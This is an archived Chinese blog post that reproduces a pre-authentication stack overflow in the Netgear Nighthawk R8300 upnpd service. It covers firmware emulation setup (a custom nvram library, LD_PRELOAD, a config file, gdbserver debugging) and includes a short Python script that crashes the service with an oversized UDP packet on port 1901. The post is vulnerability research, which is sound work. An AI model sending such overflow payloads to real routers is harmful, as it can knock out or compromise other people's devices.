---
title: Netgear Nighthawk R8300 upnpd PreAuth RCE 分析与复现
author: pfwqdxwdd
blog_name: pfwqdxwdd
blog_url: https://pfwqdxwdd.github.io/
source_url: https://pfwqdxwdd.github.io/2026/05/13/r8300
published_at: '2026-05-12'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- cve复现
- iot
summary: Netgear Nighthawk R8300 upnpd PreAuth RCE 分析与复现漏洞在usr/sbin/upnpd这个文件中 启动这个文件会遇到很多问题 这个文件缺少nvram 需要手动编译 https://toolchains.bootlin.com/
  从这个网址下gcc：下ulibc版本 raw.gi...
license: 版权归原作者所有
content_hash: sha256:cff2469bc7761473041c7956e635ff8335f4338982042b491f157b59bae49312
---

> **原文标题**：Netgear Nighthawk R8300 upnpd PreAuth RCE 分析与复现
> **作者 / 博客**：pfwqdxwdd（[pfwqdxwdd](https://pfwqdxwdd.github.io/)）
> **原文链接**：<https://pfwqdxwdd.github.io/2026/05/13/r8300>
> **发布日期**：2026-05-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

漏洞在usr/sbin/upnpd这个文件中

启动这个文件会遇到很多问题

![image-20260412184909294](./images/01.webp)

这个文件缺少nvram

需要手动编译

<https://toolchains.bootlin.com/>

从这个网址下gcc：下ulibc版本

[raw.githubusercontent.com/therealsaumil/custom_nvram/master/custom_nvram_r6250.c](https://raw.githubusercontent.com/therealsaumil/custom_nvram/master/custom_nvram_r6250.c)

这里下nvram.so的实现，

```
armv5l-gcc -Wall -fPIC -shared custom_nvram_r6250.c -o nvram.so
```

编译后

```
LD_PRELOAD="/nvram.so" /usr/sbin/upnpd
```

![image-20260412185123117](./images/02.webp)

缺少这个符号

grep -r查找有这个符合的文件，然后

```
LD_PRELOAD="/lib/libdl.so.0 /nvram.so" /usr/sbin/upnpd
```

即可运行

还需补一个配置文件

在/tmp/nvram.ini

```
upnpd_debug_level=9
lan_ipaddr=10.0.12.15
hwver=R8500
friendly_name=R8300
upnp_enable=1
upnp_turn_on=1
upnp_advert_period=30
upnp_advert_ttl=4
upnp_portmap_entry=1
upnp_duration=3600
upnp_DHCPServerConfigurable=1
wps_is_upnp=0
upnp_sa_uuid=00000000000000000000
lan_hwaddr=AA:BB:CC:DD:EE:FF
```

然后这个如果是用户级模拟，ps -ef看不到进程，gdbserver attach不到

需要系统模拟，然后ssh连上看进程号，gdbserver attach

启动脚本要留出端口映射 gdbserver的端口(1234)，udp 链接的端口(1901:1900)，ssh的端口（-p 2222），

```
ssh -p 2222 root@127.0.0.1
```

然后正常调试即可

脚本

```
#!/usr/bin/env python3
import socket
import sys

def main() -> int:
    host = sys.argv[1] if len(sys.argv) > 1 else "0.0.0.0"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 1901
    payload = b"a" * 0x2000

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sent = sock.sendto(payload, (host, port))
    sock.close()

    print(f"sent {sent} bytes to {host}:{port}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
```

这个脚本需要用0.0.0.0，127.0.0.1 发送不到

二进制程序方面

main-> sub_1D020(v13);

recvfrom限制0x1fff

![image-20260412194919571](./images/03.webp)

![image-20260412194944218](./images/04.webp)

buf copy到buf-, buf-离bp近可以造成栈溢出
